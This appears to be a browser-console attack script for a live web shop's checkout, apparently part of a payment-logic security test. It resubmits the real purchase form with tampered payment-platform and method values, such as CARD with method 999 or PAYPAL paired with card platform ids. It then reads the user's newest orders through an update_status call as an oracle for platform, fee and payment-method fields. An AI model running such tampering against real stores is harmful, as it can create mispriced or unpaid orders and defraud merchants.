// Paste into the www /en/payment/ tab as A (gamer-e92adsdef4), or run via cdp.py eval. ONE rung per run.
// Builds the body from the real #buy-card-form (keeps the saved billing fields + usid) and overrides only the rung vars.
// RUNG: 'P2R1' | 'P2R1b' | 'P1R1' | 'P1R2' | 'P1R3'   BASELINE = highest order id before this fire
(async (RUNG, BASELINE) => {
  const R = {
    P2R1: {'payment-platform':'CARD',   platform:'12', platform_method:'2', is_ajax_response:'1'},
    P2R1b:{'payment-platform':'CARD',   platform:'12', platform_method:'999', is_ajax_response:'1'},
    P1R1: {'payment-platform':'PAYPAL', platform:'5',  platform_method:'1', is_ajax_response:''},
    P1R2: {'payment-platform':'PAYPAL', platform:'12', platform_method:'3', is_ajax_response:''},
    P1R3: {'payment-platform':'PAYPAL', platform:'12', platform_method:'1', is_ajax_response:''},
    MT1:  {'payment-platform':'PAYPAL', platform:'5',  platform_method:'3', is_ajax_response:''},
  }[RUNG];
  const f = document.querySelector('#buy-card-form') || document.querySelector('form input[name=process][value=pay]')?.form;
  const fd = new URLSearchParams(new FormData(f));
  for (const [k, v] of Object.entries(R)) fd.set(k, v);
  fd.set('process', 'pay'); fd.set('ewallet', '0'); fd.set('pi', ''); fd.set('bin', ''); fd.set('ct', ''); fd.set('pp', '');
  fd.set('usid', document.querySelector('meta[name=ig-usid]').content);
  const before = Date.now();
  const r = await fetch('/en/payment/', {method:'POST', credentials:'include', redirect:'manual',
    headers:{'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8','X-Requested-With':'XMLHttpRequest'}, body:fd});
  const out = {rung:RUNG, ts:new Date(before).toISOString(), sent:Object.fromEntries([...fd].filter(([k])=>!['usid','fullname','address','holderName'].includes(k))),
               status:r.status, type:r.type, body:(r.type==='opaqueredirect'?'(302, see recorder Location)':(await r.text()).slice(0,1500))};
  // newest order → update_status oracle (plat_id / plat_fees_price / formatted_payment_method)
  const list = await (await fetch('/en/my-orders/', {credentials:'include'})).text();
  out.orders_above_baseline = [...new Set((list.match(/\b19\d{7}\b/g)||[]).map(Number))].filter(n=>n>BASELINE).sort((a,b)=>b-a);
  const id = out.orders_above_baseline[0];
  if (id) {
    const u = new URLSearchParams({process:'update_status', current_statuses:'-1', usid:fd.get('usid')});
    const j = await (await fetch(`/en/my-orders/${id}/`, {method:'POST', credentials:'include',
      headers:{'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8','X-Requested-With':'XMLHttpRequest'}, body:u})).json().catch(e=>({err:String(e)}));
    const o = j.order||{};
    out.newest_order = {id, plat_id:o.plat_id, status:o.status, order_price:o.order_price, plat_fees_price:o.plat_fees_price,
                        formatted_payment_method:o.formatted_payment_method, date:o.date};
  }
  console.log(JSON.stringify(out)); return out;
})(__RUNG__, __BASELINE__)
